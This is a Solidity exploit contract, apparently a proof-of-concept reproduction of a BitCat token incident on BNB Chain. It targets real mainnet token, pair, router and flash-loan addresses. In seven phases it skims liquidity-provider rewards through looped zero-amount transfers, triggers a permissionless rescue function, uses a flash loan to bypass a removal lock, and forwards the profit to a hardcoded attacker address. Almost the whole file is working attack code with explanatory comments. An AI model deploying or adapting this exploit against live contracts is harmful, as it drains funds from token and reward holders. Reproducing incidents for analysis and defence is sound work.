// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-03 BitCat incident (BNB Chain).
//
// Same calls as the offline Foundry suite (test/BitCat_exp.sol), with NO cheatcodes in the
// contract: a no-fee Lista Moolah USDT flash loan, the real PancakeRouter swaps / addLiquidity,
// the verified BitCat token, its USDT pair and the highFeePool. The only state the recorder sets
// outside the contract is native BNB funding (the attacker's own capital) and the block/time
// advances between steps (vm.roll / vm.warp in the suite).
//
// Why the steps are separate calls with the clock advanced between them: BitCat divides the third
// and later BitCat transfer of one tx.origin within one second by 1,000 (an anti-bot throttle). The
// value-bearing transfers (buy, add-liquidity, burn-receive, sell) must therefore each land in a
// fresh block, exactly as the real 107-transaction attack did. The recorder calls one phase per
// block and advances the clock between phases (the callScript warp/roll steps). The 5,000
// zero-amount reward-trigger transfers all sit in ONE block (a zero transfer divided by 1,000 is
// still zero), so they are a single `doTransfers(n)` call; the recorder records a representative
// round and runs the rest unrecorded for a correct final profit.
//
// The bug: every transfer to the pair runs BitCat's _splitOtherToken2Ldx(), which pays the next ten
// ldxUser addresses a slice of 60% of the token contract's LP, sized by pair.balanceOf(user) RIGHT
// NOW with no holding time and no record of prior payment. A zero-amount transfer forces that
// distribution for free, and the LP it pays the attacker raises the attacker's next payment, so the
// skim compounds. rescueToken (permissionless for 0.1 BNB) first folds the highFeePool's reward LP
// into the pool the loop pays out; a flash-loaned USDT surplus credited to the pair before a dust
// addLiquidity bypasses the removal lock so the skimmed LP burns to both sides.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IBitCat is IERC20 {
    function rescueToken(address tokenAddress, uint256 tokens) external payable returns (bool);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112, uint112, uint32);
    function burn(address) external returns (uint256, uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IRouter {
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory);
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256, uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract BitCatDrain {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IBitCat constant BITCAT = IBitCat(0xf01a088dC56006fc7b2bB084092EB7e4b9734Ca7);
    IPair constant PAIR = IPair(0x6116Cb1afb1231C90b722bD2C63e9e99dC3b66e0); // token0 = USDT, token1 = BitCat
    address constant HIGH_FEE_POOL = 0x39dF4Bcd78C2Fc4456F31690Ac13359dE3657dC3;
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

    // The attacker EOA: it deploys this contract, calls each phase, and receives the net USDT profit.
    address constant ATTACKER = 0x54ef12b5F7ACFf7334afE20324D817686d7268EB;

    uint256 constant BUY = 1000 ether; // USDT spent on the first buy, as in the attack
    uint256 constant DUST_BUY = 1 ether; // USDT for the BitCat used in the dust addLiquidity
    uint256 constant DUST_USDT = 1e15; // USDT side of the router's dust addLiquidity
    uint256 constant RESCUE_FEE = 0.1 ether; // BNB that rescueToken requires

    uint256 public funded; // USDT the attacker put in (its own capital), tracked for the net profit
    uint256 public ownLp; // LP the attacker minted for itself in addLiq()
    uint256 public rewardLp; // reward LP skimmed by the zero-amount transfer loop

    constructor() {
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        BITCAT.approve(address(ROUTER), type(uint256).max);
    }

    // Phase 1: buy BitCat (paying with USDT the contract buys from its own BNB).
    function buy() external {
        fund(BUY);
        swap(address(USDT), address(BITCAT), BUY);
    }

    // Phase 2: add the bought BitCat as liquidity -> the attacker is now by far the largest listed LP holder.
    function addLiq() external {
        ownLp = addLiquidity(0);
    }

    // Phase 3: move the NFT holders' reward LP (all of highFeePool's LP) into the token contract, where
    // the distribution loop pays it out. rescueToken is permissionless for anyone who sends 0.1 BNB.
    function rescue() external {
        BITCAT.rescueToken{value: RESCUE_FEE}(address(USDT), 0);
    }

    // Phase 4: zero-amount transfers to the pair. Each one forces _splitOtherToken2Ldx() to pay ten
    // listed LP holders from 60% of the token contract's LP by live balance; the attacker's turn pays
    // it a growing slice as its balance compounds. These all sit in one block (a zero transfer is not
    // throttled), so the recorder runs them as one call: a representative round recorded, the rest run.
    function doTransfers(uint256 n) external {
        for (uint256 i = 0; i < n; i++) {
            BITCAT.transfer(address(PAIR), 0);
        }
    }

    // Phase 5: a small buy that seeds the BitCat for the final dust addLiquidity in the flash callback.
    function smallBuy() external {
        fund(DUST_BUY + DUST_USDT);
        swap(address(USDT), address(BITCAT), DUST_BUY);
    }

    // Phase 6: credit _haveLpAmount for the skimmed reward LP with a flash-loaned USDT surplus, then
    // burn all of the LP to receive both sides (the removal lock is bypassed by the surplus credit).
    function flashBurn() external {
        rewardLp = PAIR.balanceOf(address(this)) - ownLp;
        (uint256 r0,,) = PAIR.getReserves();
        uint256 loan = rewardLp * r0 / PAIR.totalSupply();
        MOOLAH.flashLoan(address(USDT), loan, "");
    }

    // Phase 7: sell the BitCat received from the burn and forward the net USDT profit to the attacker.
    function sell() external {
        swap(address(BITCAT), address(USDT), BITCAT.balanceOf(address(this)));
        uint256 bal = USDT.balanceOf(address(this));
        if (bal > funded) USDT.transfer(ATTACKER, bal - funded);
    }

    function onMoolahFlashLoan(uint256 loan, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        addLiquidity(loan);
        PAIR.transfer(address(PAIR), PAIR.balanceOf(address(this)));
        PAIR.burn(address(this));
    }

    // Adds all of this contract's BitCat as liquidity, with `extraUsdt` more USDT than the pair's ratio
    // asks for. The BitCat goes in by a plain transfer and the USDT is sent to the pair; the router's
    // dust addLiquidity then credits _haveLpAmount from the whole USDT surplus and mints.
    function addLiquidity(uint256 extraUsdt) internal returns (uint256 lp) {
        uint256 dust = BITCAT.balanceOf(address(this)) / 1000;
        BITCAT.transfer(address(PAIR), BITCAT.balanceOf(address(this)) - dust);
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        uint256 usdt = (BITCAT.balanceOf(address(PAIR)) - r1) * r0 / r1;
        // Phase 2 (extraUsdt == 0): the attacker buys the whole ratio USDT with its own BNB.
        // Flash callback (extraUsdt == loan): the flash loan supplies `extraUsdt`, but the attacker must
        // still provide the pool-ratio `usdt` for the dust addLiquidity from its own capital. The offline
        // Foundry suite got this for free because Foundry's default test-contract address happens to
        // already hold ~26.54 USDT on the BSC fork (an address artifact, NOT part of the attack); a
        // freshly deployed exploit contract holds none, so the attacker funds the ratio dust here. The
        // DUST_USDT the router pulls is still covered by the 1e15 left over from smallBuy().
        fund(extraUsdt == 0 ? usdt + DUST_USDT : usdt);
        USDT.transfer(address(PAIR), usdt + extraUsdt);
        ROUTER.addLiquidity(address(USDT), address(BITCAT), DUST_USDT, dust, 0, 0, address(this), block.timestamp);
        lp = PAIR.balanceOf(address(this));
    }

    // Buys `amount` USDT with the contract's BNB: the attacker's own funds.
    function fund(uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (WBNB, address(USDT));
        ROUTER.swapETHForExactTokens{value: address(this).balance / 2}(amount, path, address(this), block.timestamp);
        funded += amount;
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }

    receive() external payable {}
}
